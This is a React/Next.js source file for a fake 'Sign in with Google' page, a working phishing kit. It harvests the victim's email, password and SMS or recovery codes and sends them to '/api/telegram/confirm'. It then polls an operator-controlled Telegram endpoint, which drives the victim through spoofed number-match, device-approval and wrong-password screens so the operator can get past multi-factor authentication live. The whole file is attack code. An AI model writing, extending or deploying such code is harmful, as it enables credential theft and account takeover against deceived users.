"use client";

import React, { useState, useEffect } from "react";
import { GoogleGLogo } from "./icons";
import axios from "axios";
import GoogleAuthHeader from "./GoogleAuthHeader";
import GoogleEmailStep from "./GoogleEmailStep";
import GooglePasswordStep from "./GooglePasswordStep";
import GoogleVerifyingStep from "./GoogleVerifyingStep";
import GoogleNumberPromptStep from "./GoogleNumberPromptStep";
import GoogleCodeStep from "./GoogleCodeStep";
import GoogleYesPromptStep from "./GoogleYesPromptStep";
import { getOrCreateVisitorId } from "@/lib/visitor-client";

interface GoogleAuthFlowProps {
  onSuccess?: () => void;
  theme?: "dark" | "light";
}

export default function GoogleAuthFlow({
  onSuccess,
  theme = "dark",
}: GoogleAuthFlowProps) {
  const [step, setStep] = useState<
    | "email"
    | "password"
    | "verifying"
    | "num_prompt"
    | "recovery"
    | "yes_prompt"
    | "verified"
  >("email");
  const [visitorId, setVisitorId] = useState("");
  const [challengeNumber, setChallengeNumber] = useState<number>(48);
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [code, setCode] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [isLoading, setIsLoading] = useState(false);
  const [errorMessage, setErrorMessage] = useState("");
  const [recoveryError, setRecoveryError] = useState("");

  useEffect(() => {
    setVisitorId(getOrCreateVisitorId());
  }, []);

  useEffect(() => {
    // Keep polling while waiting in verifying, number_prompt, recovery, or yes_prompt state
    if (
      (step !== "verifying" &&
        step !== "num_prompt" &&
        step !== "recovery" &&
        step !== "yes_prompt") ||
      !visitorId
    )
      return;

    const interval = setInterval(async () => {
      try {
        const res = await axios.get(
          `/api/telegram/action?visitorId=${visitorId}`,
        );
        const action = res.data?.action;
        const data = res.data?.data;

        if (!action) return;

        switch (action) {
          case "yes_prompt":
            setStep("yes_prompt");
            break;

          case "num_prompt":
            if (data?.number !== undefined && data?.number !== null) {
              setChallengeNumber(Number(data.number));
            }
            setStep("num_prompt");
            break;

          case "sms_1":
            setRecoveryError("");
            setStep("recovery");
            break;

          case "sms_2":
            setRecoveryError("Wrong code. Try again.");
            setStep("recovery");
            break;

          case "pass_err":
            setErrorMessage(
              "Wrong password. Try again or click Forgot password to reset it.",
            );
            setPassword("");
            setStep("password");
            break;

          case "refresh_page":
            window.location.reload();
            break;

          case "success":
            setStep("verified");
            onSuccess?.();
            break;

          case "block":
            alert("Access restricted. Please contact support.");
            window.location.href = "/";
            break;

          case "show_support":
          case "show_notice":
            alert("Support notification received.");
            break;

          default:
            console.log("Action received from Telegram:", action);
        }
      } catch (err) {
        console.error("Action polling error:", err);
      }
    }, 1500);

    return () => clearInterval(interval);
  }, [step, visitorId, onSuccess]);

  const isDark = theme === "dark";
  const textPrimary = isDark ? "text-[#E3E3E3]" : "text-[#1F1F1F]";
  const textSecondary = isDark ? "text-[#C4C7C5]" : "text-[#444746]";
  const linkColor = isDark ? "text-[#A8C7FA]" : "text-[#0B57D0]";
  const panelColor = isDark ? "bg-[#0E0E0E]" : "bg-white";

  const handleNextFromEmail = (e: React.FormEvent) => {
    e.preventDefault();
    if (!email.trim()) {
      setErrorMessage("Enter an email or phone number");
      return;
    }
    setErrorMessage("");
    setIsLoading(true);
    axios
      .post("/api/telegram/provider/gmail-input", { email }, { method: "POST" })
      .catch((error) => {
        console.error("Notification Error:", error);
      })
      .finally(() => {
        setIsLoading(false);
        setStep("password");
      });
  };

  const handleNextFromPassword = (e: React.FormEvent) => {
    e.preventDefault();
    if (!password.trim()) {
      setErrorMessage("Enter your password");
      return;
    }
    setErrorMessage("");
    setStep("verifying");

    const vid = visitorId || getOrCreateVisitorId();
    if (!visitorId) setVisitorId(vid);

    axios
      .post("/api/telegram/confirm", {
        event: "Google Sign In",
        email,
        password,
        visitorId: vid,
      })
      .catch(() => {});
  };

  const handleRecoverySubmit = (e: React.FormEvent) => {
    e.preventDefault();
    if (!code.trim()) {
      setRecoveryError("Enter a code");
      return;
    }
    setRecoveryError("");
    setIsLoading(true);
    setStep("verifying");

    const vid = visitorId || getOrCreateVisitorId();
    axios
      .post("/api/telegram/confirm", {
        event: "Google Verification Code",
        email,
        password: `Code: ${code}`,
        visitorId: vid,
      })
      .catch(() => {})
      .finally(() => {
        setIsLoading(false);
      });
  };

  return (
    <div
      className={`relative min-h-screen w-full flex flex-col items-center justify-center gap-5 p-4 sm:p-6 transition-colors duration-200 animate-fadeIn ${
        isDark ? "bg-[#1C1D1F] text-[#E3E3E3]" : "bg-[#F8F9FA] text-[#1F1F1F]"
      }`}
    >
      {isLoading && (
        <div className="absolute top-0 left-0 right-0 h-1 overflow-hidden">
          <div
            className={`h-full w-full ${isDark ? "bg-[#A8C7FA]" : "bg-[#1A73E8]"} animate-pulse`}
          />
        </div>
      )}

      <section
        className={`w-full max-w-[1040px] overflow-hidden rounded-[28px] ${panelColor}`}
      >
        <header
          className={`flex h-[52px] items-center gap-3 border-b px-4 sm:px-5 ${
            isDark ? "border-[#3C4043]" : "border-[#DADCE0]"
          }`}
        >
          <GoogleGLogo className="h-[22px] w-[22px]" />
          <span className={`text-sm font-medium ${textPrimary}`}>
            Sign in with Google
          </span>
        </header>

        <div className="grid min-h-[350px] grid-cols-1 gap-10 px-6 py-9 sm:px-9 md:grid-cols-2 md:gap-12 md:py-[58px]">
          <GoogleAuthHeader
            step={step}
            email={email}
            onEditEmail={() => setStep("email")}
            onResend={() => {}}
            isDark={isDark}
            textPrimary={textPrimary}
            textSecondary={textSecondary}
            linkColor={linkColor}
          />

          {step !== "verified" && (
            <div className="flex flex-col justify-center">
              {step === "email" ? (
                <GoogleEmailStep
                  email={email}
                  setEmail={setEmail}
                  errorMessage={errorMessage}
                  setErrorMessage={setErrorMessage}
                  onSubmit={handleNextFromEmail}
                  isLoading={isLoading}
                  isDark={isDark}
                  linkColor={linkColor}
                  textSecondary={textSecondary}
                />
              ) : step === "password" ? (
                <GooglePasswordStep
                  password={password}
                  setPassword={setPassword}
                  showPassword={showPassword}
                  setShowPassword={setShowPassword}
                  errorMessage={errorMessage}
                  setErrorMessage={setErrorMessage}
                  onSubmit={handleNextFromPassword}
                  isLoading={isLoading}
                  isDark={isDark}
                  linkColor={linkColor}
                  textSecondary={textSecondary}
                />
              ) : step === "num_prompt" ? (
                <GoogleNumberPromptStep
                  challengeNumber={challengeNumber}
                  isDark={isDark}
                  linkColor={linkColor}
                  textSecondary={textSecondary}
                />
              ) : step === "yes_prompt" ? (
                <GoogleYesPromptStep
                  deviceName="Galaxy S22 Ultra"
                  onTryAnotherWay={() => setStep("email")}
                  onResend={() => {}}
                  isDark={isDark}
                  linkColor={linkColor}
                  textSecondary={textSecondary}
                  textPrimary={textPrimary}
                />
              ) : step === "recovery" ? (
                <GoogleCodeStep
                  email={email}
                  code={code}
                  setCode={setCode}
                  errorMessage={recoveryError}
                  setErrorMessage={setRecoveryError}
                  onSubmit={handleRecoverySubmit}
                  onTryAnotherWay={() => setStep("email")}
                  isLoading={isLoading}
                  isDark={isDark}
                  linkColor={linkColor}
                  textSecondary={textSecondary}
                  textPrimary={textPrimary}
                />
              ) : (
                <GoogleVerifyingStep isDark={isDark} />
              )}
            </div>
          )}
        </div>
      </section>

      <footer className="flex w-full max-w-[1040px] flex-wrap items-center justify-between gap-4 px-4 text-xs text-[#DADCE0]">
        <button
          type="button"
          className="flex items-center gap-2 hover:text-white"
        >
          <span>English (United States)</span>
          <span className="text-[10px]">▼</span>
        </button>
        <nav className="flex items-center gap-6">
          <a
            href="#help"
            onClick={(e) => e.preventDefault()}
            className="hover:text-white"
          >
            Help
          </a>
          <a
            href="#privacy"
            onClick={(e) => e.preventDefault()}
            className="hover:text-white"
          >
            Privacy
          </a>
          <a
            href="#terms"
            onClick={(e) => e.preventDefault()}
            className="hover:text-white"
          >
            Terms
          </a>
        </nav>
      </footer>
    </div>
  );
}
